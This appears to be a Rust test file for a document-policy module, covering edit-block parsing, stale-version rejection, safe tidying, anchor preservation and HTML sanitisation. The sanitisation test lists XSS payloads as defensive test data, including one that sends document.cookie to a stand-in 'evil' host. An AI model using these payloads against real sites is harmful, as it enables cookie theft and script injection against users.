//! Behavioural tests for the pure document policies in
//! `odysseus_services::document_policy`.
//!
//! These pin the four load-bearing decisions: a stale document version is
//! refused, tidy never deletes on length alone, HTML sanitisation removes
//! active content while keeping deep links, and FIND/REPLACE parsing survives
//! missing markers and multibyte text. A stubbed or simplified policy fails
//! at least one test in every group.

use odysseus_services::document_policy::{
    AnchorPreservation, ApplyOutcome, DocumentState, DuplicateCandidate, EditBlock,
    ExpectedVersion, JunkReason, OneShotClaim, StaleReason, TidyCandidate, TidyDecision,
    VersionClaim, VersionGuard, apply_edits, check_version_claim, choose_keeper, collect_anchors,
    compare_anchors, duplicate_key, parse_edit_blocks, parse_suggest_blocks, sanitize_html,
    tidy_decision,
};

// ── T0905: FIND/REPLACE block parsing ──────────────────────────────────────

#[test]
fn edit_blocks_parse_complete_blocks_and_ignore_broken_ones() {
    let source = concat!(
        "preamble\n",
        "<<<FIND>>>\nold text\n<<<REPLACE>>>\nnew text\n<<<END>>>\n",
        "between\n",
        "<<<FIND>>>\nsecond\n<<<REPLACE>>>\nsecond new\n<<<END>>>\n",
    );
    let blocks = parse_edit_blocks(source);
    assert_eq!(blocks.len(), 2, "only complete blocks may be returned");
    assert_eq!(
        blocks[0],
        EditBlock {
            find: "old text".to_owned(),
            replace: "new text".to_owned(),
        }
    );
    assert_eq!(
        blocks[1],
        EditBlock {
            find: "second".to_owned(),
            replace: "second new".to_owned(),
        }
    );

    // Each missing-marker shape on its own is discarded, not panicked on.
    assert_eq!(
        parse_edit_blocks("<<<FIND>>>\nmissing the end\n<<<REPLACE>>>\nnever applied\n"),
        Vec::new()
    );
    assert_eq!(
        parse_edit_blocks("<<<FIND>>>\nno separator here\n<<<END>>>\n"),
        Vec::new()
    );
}

#[test]
fn edit_blocks_are_safe_on_multibyte_and_missing_markers() {
    // Japanese, emoji and combining marks mix byte widths; marker boundaries
    // are ASCII so slicing must never land inside a code point.
    let multibyte = "<<<FIND>>>\n日本語 🚀 résumé\n<<<REPLACE>>>\n中文 ✅ café\n<<<END>>>";
    let blocks = parse_edit_blocks(multibyte);
    assert_eq!(blocks.len(), 1);
    assert_eq!(blocks[0].find, "日本語 🚀 résumé");
    assert_eq!(blocks[0].replace, "中文 ✅ café");

    assert_eq!(parse_edit_blocks(""), Vec::new());
    assert_eq!(parse_edit_blocks("<<<FIND>>>\nonly a start"), Vec::new());
    assert_eq!(
        parse_edit_blocks("<<<REPLACE>>>\nno find\n<<<END>>>"),
        Vec::new()
    );
    assert_eq!(parse_edit_blocks("日本語 <<<FIND>>>\n🚀"), Vec::new());
    assert_eq!(parse_edit_blocks("<<<END>>> 日本語 🚀"), Vec::new());
}

#[test]
fn suggest_blocks_skip_noops_and_number_the_survivors() {
    let source = concat!(
        "<<<FIND>>>\nalpha\n<<<SUGGEST>>>\nbeta\n<<<REASON>>>\n more accurate\n<<<END>>>\n",
        "<<<FIND>>>\nsame\n<<<SUGGEST>>>\n same \n<<<REASON>>>\nbetter\n<<<END>>>\n",
        "<<<FIND>>>\ngamma\n<<<SUGGEST>>>\ndelta\n<<<REASON>>>\nNo change needed\n<<<END>>>\n",
        "<<<FIND>>>\nελληνικά\n<<<SUGGEST>>>\nελληνικά!\n<<<REASON>>>\n πιο σαφές\n<<<END>>>\n",
        // "clear" is a substring skip phrase, so "clearer now" is dropped too.
        "<<<FIND>>>\nepsilon\n<<<SUGGEST>>>\nzeta\n<<<REASON>>>\n clearer now\n<<<END>>>\n",
    );
    let suggestions = parse_suggest_blocks(source);
    assert_eq!(suggestions.len(), 2);
    assert_eq!(suggestions[0].id, "sugg-1");
    assert_eq!(suggestions[0].find, "alpha");
    assert_eq!(suggestions[0].replace, "beta");
    assert_eq!(suggestions[0].reason, "more accurate");
    assert_eq!(suggestions[1].id, "sugg-2");
    assert_eq!(suggestions[1].reason, "πιο σαφές");
}

#[test]
fn apply_edits_replaces_once_and_retries_a_line_number_gutter() {
    let edits = vec![
        EditBlock {
            find: "Hello".to_owned(),
            replace: "Bonjour".to_owned(),
        },
        EditBlock {
            find: "1\tsecond line\n2\tthird line".to_owned(),
            replace: "replaced lines".to_owned(),
        },
        EditBlock {
            find: "absent".to_owned(),
            replace: "unused".to_owned(),
        },
    ];
    let document = "Hello, Hello\nsecond line\nthird line\n";
    let outcome = apply_edits(document, &edits);
    assert_eq!(
        outcome,
        ApplyOutcome::Applied {
            content: "Bonjour, Hello\nreplaced lines\n".to_owned(),
            applied: 2,
            skipped: 1,
        }
    );
    assert_eq!(
        apply_edits(document, &[]),
        ApplyOutcome::NoMatch { skipped: 0 }
    );
}

// ── T0905 / T0916: optimistic concurrency ──────────────────────────────────

#[test]
fn a_stale_version_is_rejected() {
    let current = DocumentState::new(4, "digest-v4");
    let claim_for_old_version = VersionClaim::for_version(3);
    assert_eq!(
        check_version_claim(Some(&current), &claim_for_old_version),
        VersionGuard::Stale(StaleReason::VersionMismatch {
            expected: 3,
            actual: 4,
        })
    );
    assert!(matches!(
        check_version_claim(Some(&current), &VersionClaim::for_version(5)),
        VersionGuard::Stale(_)
    ));
}

#[test]
fn an_equal_version_is_accepted_once() {
    let state = DocumentState::new(4, "digest-v4");
    let equal = VersionClaim::for_version(4);
    assert_eq!(
        check_version_claim(Some(&state), &equal),
        VersionGuard::Accepted
    );

    let mut claim = OneShotClaim::new(equal);
    assert_eq!(claim.claim(Some(&state)), VersionGuard::Accepted);
    // A second claim with the same seal cannot write again.
    assert_eq!(claim.claim(Some(&state)), VersionGuard::Spent);

    // The store advances the version after the first write; replaying the old
    // seal against the new state is stale even without the one-shot wrapper.
    let advanced = DocumentState::new(5, "digest-v5");
    assert!(matches!(
        check_version_claim(Some(&advanced), &VersionClaim::for_version(4)),
        VersionGuard::Stale(_)
    ));
}

#[test]
fn digest_bad_versions_and_missing_documents_fail_closed() {
    let state = DocumentState::new(2, "abc123");
    assert_eq!(
        check_version_claim(Some(&state), &VersionClaim::sealed(2, "different")),
        VersionGuard::Stale(StaleReason::DigestMismatch)
    );
    assert_eq!(
        check_version_claim(Some(&state), &VersionClaim::sealed(2, " ABC123 ")),
        VersionGuard::Accepted
    );
    assert_eq!(
        check_version_claim(
            Some(&state),
            &VersionClaim::from_context(Some("not-a-number"), None)
        ),
        VersionGuard::Stale(StaleReason::InvalidExpectation)
    );
    assert_eq!(
        check_version_claim(Some(&state), &VersionClaim::from_context(None, None)),
        VersionGuard::Unguarded
    );
    assert_eq!(
        check_version_claim(Some(&state), &VersionClaim::from_context(None, Some(""))),
        VersionGuard::Unguarded
    );
    assert!(matches!(
        check_version_claim(None, &VersionClaim::for_version(2)),
        VersionGuard::Stale(_)
    ));
    assert_eq!(
        check_version_claim(None, &VersionClaim::unsealed()),
        VersionGuard::Unguarded
    );
    assert_eq!(
        VersionClaim::from_context(Some("7"), None).version,
        ExpectedVersion::Value(7)
    );
}

// ── T0906: tidy without length-based deletion ──────────────────────────────

fn old_document(title: &str, content: &str) -> TidyCandidate {
    TidyCandidate {
        title: title.to_owned(),
        content: content.to_owned(),
        age_seconds: Some(10_000),
        is_email: false,
    }
}

#[test]
fn a_short_document_is_never_pruned_for_being_short() {
    for content in ["x", "Hi", "note", "💡", "a b c"] {
        assert_eq!(
            tidy_decision(&old_document("My note", content)),
            TidyDecision::Keep,
            "content {content:?} is short but legitimate"
        );
    }
    // A heading plus a one-word body is still not empty and still kept.
    assert_eq!(
        tidy_decision(&old_document("Short", "## Idea\nx")),
        TidyDecision::Keep
    );
}

#[test]
fn tidy_still_deletes_empty_junk_and_quote_only_documents() {
    assert_eq!(
        tidy_decision(&old_document("Untitled", "   \n")),
        TidyDecision::Delete(JunkReason::Empty)
    );
    assert_eq!(
        tidy_decision(&old_document("Untitled", "# Untitled")),
        TidyDecision::Delete(JunkReason::Empty)
    );
    assert!(matches!(
        tidy_decision(&old_document("test", "a real looking body")),
        TidyDecision::Delete(_)
    ));
    assert!(matches!(
        tidy_decision(&old_document("Fine", "asdf")),
        TidyDecision::Delete(_)
    ));

    let quote_chain = old_document(
        "Re: thread",
        "> old line\n> more quoted\nOn Tue wrote:\n> end",
    );
    assert!(matches!(
        tidy_decision(&quote_chain),
        TidyDecision::Delete(_)
    ));
}

#[test]
fn freshness_graces_keep_documents_being_edited() {
    let mut fresh = old_document("Untitled", "");
    fresh.age_seconds = Some(899);
    assert_eq!(tidy_decision(&fresh), TidyDecision::Keep);
    fresh.age_seconds = Some(1_200);
    assert_eq!(tidy_decision(&fresh), TidyDecision::Keep);
    fresh.age_seconds = Some(1_800);
    assert!(matches!(tidy_decision(&fresh), TidyDecision::Delete(_)));
}

#[test]
fn duplicate_keys_erase_volatile_ids_and_choose_the_fullest_copy() {
    let first = duplicate_key("  My   Report ", "Hi upload_id=\"one\" id=ann-aBc_1");
    let second = duplicate_key("my report", "Hi upload_id=\"two\" id=ann-zZz_9");
    assert_eq!(
        first, second,
        "volatile ids must not split a duplicate group"
    );
    assert_ne!(
        duplicate_key("other", "Hi upload_id=\"one\""),
        first,
        "titles must still distinguish groups"
    );

    let short = DuplicateCandidate {
        id: "short",
        title: "My Report",
        content: "Hi",
        updated_epoch: Some(900),
    };
    let full = DuplicateCandidate {
        id: "full",
        title: "My Report",
        content: "Hi, a much more complete report body",
        updated_epoch: None,
    };
    assert_eq!(choose_keeper(&[short.clone(), full.clone()]), Some("full"));
    // Equal real length: a present timestamp wins; NULL never panics.
    let no_timestamp = DuplicateCandidate {
        id: "no-timestamp",
        title: "My Report",
        content: "Hi",
        updated_epoch: None,
    };
    let with_timestamp = DuplicateCandidate {
        id: "with-timestamp",
        title: "My Report",
        content: "Hi",
        updated_epoch: Some(1),
    };
    assert_eq!(
        choose_keeper(&[no_timestamp, with_timestamp]),
        Some("with-timestamp")
    );
}

// ── T0914: deep-link anchors survive a rewrite ─────────────────────────────

#[test]
fn heading_slugs_and_deep_links_survive_a_body_only_rewrite() {
    let original = concat!(
        "# Title\n\n",
        "## Introduction\n\nold body\n\n",
        "## Introduction\n\nsecond body\n\n",
        "## API Reference\n\n[Doc](#document-abc-123) and #note-7\n",
    );
    let snapshot = collect_anchors(original);
    assert_eq!(
        snapshot.heading_slugs,
        ["title", "introduction", "introduction-1", "api-reference"]
    );
    assert_eq!(snapshot.entity_links, ["#document-abc-123", "#note-7"]);

    let edits = [EditBlock {
        find: "old body".to_owned(),
        replace: "a completely different body".to_owned(),
    }];
    let content = match apply_edits(original, &edits) {
        ApplyOutcome::Applied {
            content,
            applied,
            skipped,
        } => {
            assert_eq!((applied, skipped), (1, 0));
            content
        }
        ApplyOutcome::NoMatch { .. } => String::new(),
    };
    assert_eq!(
        compare_anchors(original, &content),
        AnchorPreservation::Preserved
    );
}

#[test]
fn a_rewrite_that_drops_an_anchor_is_detected() {
    let original = "## Findings\n\nSee [Doc](#document-abc).\n";
    let rewritten = "## Other\n\nSee [Doc](#document-abc).\n";
    assert_eq!(
        compare_anchors(original, rewritten),
        AnchorPreservation::Lost {
            missing: vec!["findings".to_owned()]
        }
    );
    let without_link = "## Findings\n\nNo link here.\n";
    assert_eq!(
        compare_anchors(original, without_link),
        AnchorPreservation::Lost {
            missing: vec!["#document-abc".to_owned()]
        }
    );
}

#[test]
fn fenced_code_headings_are_not_counted_as_anchors() {
    let markdown = "```md\n## Fake Heading\n```\n\n## Real Heading\n";
    let snapshot = collect_anchors(markdown);
    assert_eq!(snapshot.heading_slugs, ["real-heading"]);
    assert_eq!(snapshot.entity_links, Vec::<String>::new());
}

// ── T0915: HTML sanitisation policy ────────────────────────────────────────

#[test]
fn every_python_xss_vector_is_neutralised() {
    // The four vectors from `test_security_regressions.py:1219-1224`, plus the
    // mutation-XSS variants guarded by `static/js/markdown.js:193-217`.
    let vectors = [
        "<script>alert(document.domain)</script>",
        "<img src=x onerror=\"fetch('//evil/'+document.cookie)\">",
        "<svg onload=alert(1)>",
        "<a href=\"javascript:alert(1)\">x</a>",
        "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        "<a href=\"java\tscript:alert(1)\">x</a>",
        "<img src=\"data:text/html,<script>alert(1)</script>\">",
        "<div style=\"background:url(javascript:alert(1))\">x</div>",
        "<img srcset=\"javascript:alert(1) 1x, /safe.png 2x\">",
        "<a href=\"vbscript:msgbox(1)\" onmouseover=\"alert(1)\">x</a>",
        "<math><mtext><table><mglyph><style><img onerror=alert(1)></style>",
    ];
    for vector in vectors {
        let output = sanitize_html(vector).to_ascii_lowercase();
        assert!(!output.contains("<script"), "vector: {vector}");
        assert!(!output.contains("<iframe"), "vector: {vector}");
        assert!(!output.contains("<svg"), "vector: {vector}");
        assert!(!output.contains("<math"), "vector: {vector}");
        assert!(!output.contains("onerror="), "vector: {vector}");
        assert!(!output.contains("onload="), "vector: {vector}");
        assert!(!output.contains("onmouseover="), "vector: {vector}");
        assert!(!output.contains("srcdoc="), "vector: {vector}");
        assert!(!output.contains("javascript:"), "vector: {vector}");
        assert!(!output.contains("vbscript:"), "vector: {vector}");
        assert!(!output.contains("data:"), "vector: {vector}");
        assert!(!output.contains("expression("), "vector: {vector}");
    }
}

#[test]
fn sanitisation_preserves_deep_link_anchors_and_safe_formatting() {
    let html = concat!(
        "<h2 id=\"findings\">Findings</h2>",
        "<a href=\"#document-abc-123\" onclick=\"steal()\">Doc</a>",
        "<a href=\"https://example.com/p\" rel=\"noopener\">source</a>",
        "<details><summary>Raw</summary>content</details>",
    );
    let output = sanitize_html(html);
    assert!(output.contains("<h2 id=\"findings\">"));
    assert!(output.contains("href=\"#document-abc-123\""));
    assert!(output.contains("href=\"https://example.com/p\""));
    assert!(output.contains("<details>") && output.contains("<summary>"));
    assert!(!output.contains("onclick="));

    // Plain markdown text (including a bare deep link) is passed through.
    let text = "See [Doc](#document-abc-123) and #note-7.";
    assert_eq!(sanitize_html(text), text);
}

// ── critic regressions ──────────────────────────────────────────────────────

#[test]
fn a_blank_find_replaces_the_whole_email_body_not_a_skip() {
    use odysseus_services::document_policy::{
        BlankFindOutcome, apply_blank_find, apply_edits_for_document,
    };

    let edit = EditBlock {
        find: String::new(),
        replace: "New body".to_owned(),
    };
    // Python's EditDocumentTool.execute replaces an email document's whole
    // body and reports applied=1 — the port used to skip blank FINDs.
    match apply_edits_for_document("Old body", &[edit], true) {
        ApplyOutcome::Applied {
            content,
            applied,
            skipped,
        } => {
            assert_eq!(content, "New body");
            assert_eq!(applied, 1);
            assert_eq!(skipped, 0);
        }
        other @ ApplyOutcome::NoMatch { .. } => {
            assert_eq!(format!("{other:?}"), "expected a whole-body replacement");
        }
    }
    assert_eq!(
        apply_blank_find("New body", true),
        BlankFindOutcome::WholeBody {
            content: "New body".to_owned(),
            applied: 1,
        }
    );
    assert_eq!(
        apply_blank_find("New body", false),
        BlankFindOutcome::Error {
            message: "FIND text cannot be blank".to_owned(),
        }
    );
}

#[test]
fn a_header_line_does_not_count_towards_the_quote_ratio() {
    // The critic's HIGH finding: a 3-line note with one quote, one "wrote:"
    // header and a real 7-char note has quote_ratio 1/3, below Python's 0.4,
    // so it must be KEPT. Counting the header deleted a live note.
    let candidate = TidyCandidate {
        title: "note".to_owned(),
        content: "On Jan 1, Alice wrote:\n> older text\nmy note".to_owned(),
        age_seconds: Some(3600),
        is_email: true,
    };
    assert_eq!(tidy_decision(&candidate), TidyDecision::Keep);
}
